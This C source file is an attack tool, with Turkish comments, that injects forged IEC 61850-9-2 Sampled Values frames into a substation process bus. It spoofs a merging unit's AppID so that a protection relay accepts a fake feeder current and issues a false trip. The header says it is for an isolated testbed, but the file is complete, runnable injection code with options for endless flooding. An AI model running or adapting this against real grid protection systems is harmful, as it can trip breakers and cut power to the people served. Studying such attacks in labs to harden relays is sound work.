/*
 * ============================================================================
 *  sv_attacker.c — IEC 61850-9-2 Sampled Values (SV) FDIA injector
 * ============================================================================
 *  TESTBED / EGITIM AMACLIDIR. Yalnizca izole laboratuvar ortaminda
 *  (process bus VLAN10) kullanilmalidir.
 *
 *  Amac:
 *    Mesru MU'nun SV yayiniyla ayni AppID'yi (0x4000) kullanarak, koruma
 *    IED'sine sahte olcum degerleri enjekte eder. Koruma IED'si SV abonesi
 *    yalnizca AppID'ye baktigi icin yabanci kaynak MAC'ten gelen cerceveler
 *    de kabul edilir. i_f1 (offset 32) esigi asarsa yanlis trip tetiklenir.
 *
 *  Kullanim:
 *    ./sv_attacker -i eth0 -c 20 -p 20 -v 500
 *      -i <iface>   Process Bus arayuzu (varsayilan: eth0)
 *      -c <adet>    Gonderilecek SV cercevesi (varsayilan: 10, 0 = sonsuz)
 *      -p <ms>      Cerceveler arasi bekleme (varsayilan: 20)
 *      -v <amper>   Enjekte edilecek i_f1 degeri (varsayilan: 500.0)
 *      -s <svid>    SV ID (varsayilan: MU01)
 *
 *  Cikti:
 *    logs/attack_log.csv  ->  <ts>,sv,0x4000,<smpCnt>,<i_f1>,<idx>,SENT
 * ============================================================================
 */
#define _DEFAULT_SOURCE 1

#include "sv_publisher.h"

#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/time.h>
#include <time.h>
#include <unistd.h>

static volatile int running = 1;

static void on_sig(int s) { (void)s; running = 0; }

static void now_ts(char *buf, size_t len) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    struct tm *t = localtime(&tv.tv_sec);
    char base[32];
    strftime(base, sizeof(base), "%Y-%m-%dT%H:%M:%S", t);
    snprintf(buf, len, "%s.%03ld", base, tv.tv_usec / 1000);
}

int main(int argc, char **argv) {
    const char *iface = "eth0";
    const char *svid = "MU01";
    int count = 10;
    int period_ms = 20;
    double i_f1 = 500.0;

    int i;
    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "-i") == 0 && i + 1 < argc) iface = argv[++i];
        else if (strcmp(argv[i], "-c") == 0 && i + 1 < argc) count = atoi(argv[++i]);
        else if (strcmp(argv[i], "-p") == 0 && i + 1 < argc) period_ms = atoi(argv[++i]);
        else if (strcmp(argv[i], "-v") == 0 && i + 1 < argc) i_f1 = atof(argv[++i]);
        else if (strcmp(argv[i], "-s") == 0 && i + 1 < argc) svid = argv[++i];
        else if (strcmp(argv[i], "-h") == 0) {
            printf("Kullanim: %s [-i iface] [-c adet] [-p ms] [-v i_f1] [-s svid]\n", argv[0]);
            return 0;
        }
    }

    signal(SIGINT, on_sig);
    signal(SIGTERM, on_sig);

    printf("========================================================\n");
    printf(" SV FDIA ARACI — yalnizca izole testbed ortami\n");
    printf("========================================================\n");
    printf(" Arayuz : %s\n", iface);
    printf(" SV ID  : %s\n", svid);
    printf(" AppID  : 0x4000\n");
    printf(" Adet   : %s\n", count == 0 ? "sinirsiz" : "sinirli");
    printf(" Aralik : %d ms\n", period_ms);
    printf(" i_f1   : %.2f A\n", i_f1);
    printf("--------------------------------------------------------\n");

    /* Mesru MU ile ayni cerceve parametreleri (AppID 0x4000, standard SV MAC) */
    CommParameters p;
    memset(&p, 0, sizeof(p));
    p.vlanPriority = 4;
    p.vlanId = 0;
    p.appId = 0x4000;
    uint8_t dst[6] = {0x01, 0x0c, 0xcd, 0x04, 0x00, 0x01};
    memcpy(p.dstAddress, dst, 6);

    SVPublisher pub = SVPublisher_create(&p, iface);
    if (!pub) {
        fprintf(stderr, "HATA: SVPublisher olusturulamadi (iface=%s)\n", iface);
        return 1;
    }

    SVPublisher_ASDU asdu = SVPublisher_addASDU(pub, svid, NULL, 1);
    SVPublisher_ASDU_addFLOAT64(asdu); /*  0: v_hv */
    SVPublisher_ASDU_addFLOAT64(asdu); /*  8: i_hv */
    SVPublisher_ASDU_addFLOAT64(asdu); /* 16: i_lv */
    SVPublisher_ASDU_addFLOAT64(asdu); /* 24: v_mv */
    SVPublisher_ASDU_addFLOAT64(asdu); /* 32: i_f1  (birincil) */
    SVPublisher_ASDU_addFLOAT64(asdu); /* 40: i_f2 */
    SVPublisher_setupComplete(pub);

    FILE *log = fopen("logs/attack_log.csv", "a");
    uint16_t smp = (uint16_t)(time(NULL) & 0xffff);

    int sent = 0;
    while (running && (count == 0 || sent < count)) {
        SVPublisher_ASDU_setFLOAT64(asdu, 0, 138000.0);
        SVPublisher_ASDU_setFLOAT64(asdu, 8, 0.0);
        SVPublisher_ASDU_setFLOAT64(asdu, 16, 0.0);
        SVPublisher_ASDU_setFLOAT64(asdu, 24, 18000.0);
        SVPublisher_ASDU_setFLOAT64(asdu, 32, i_f1);
        SVPublisher_ASDU_setFLOAT64(asdu, 40, 0.0);
        smp++;
        SVPublisher_ASDU_setSmpCnt(asdu, smp);
        SVPublisher_publish(pub);
        sent++;

        if (log) {
            char ts[64];
            now_ts(ts, sizeof(ts));
            fprintf(log, "%s,sv,0x4000,%u,%.2f,%d,SENT\n", ts, smp, i_f1, sent);
            fflush(log);
        }

        if (period_ms > 0)
            usleep((useconds_t)period_ms * 1000);
    }

    if (log) fclose(log);
    SVPublisher_destroy(pub);
    printf("[BITTI] Toplam %d sahte SV cercevesi gonderildi (i_f1=%.2f A).\n",
           sent, i_f1);
    return 0;
}
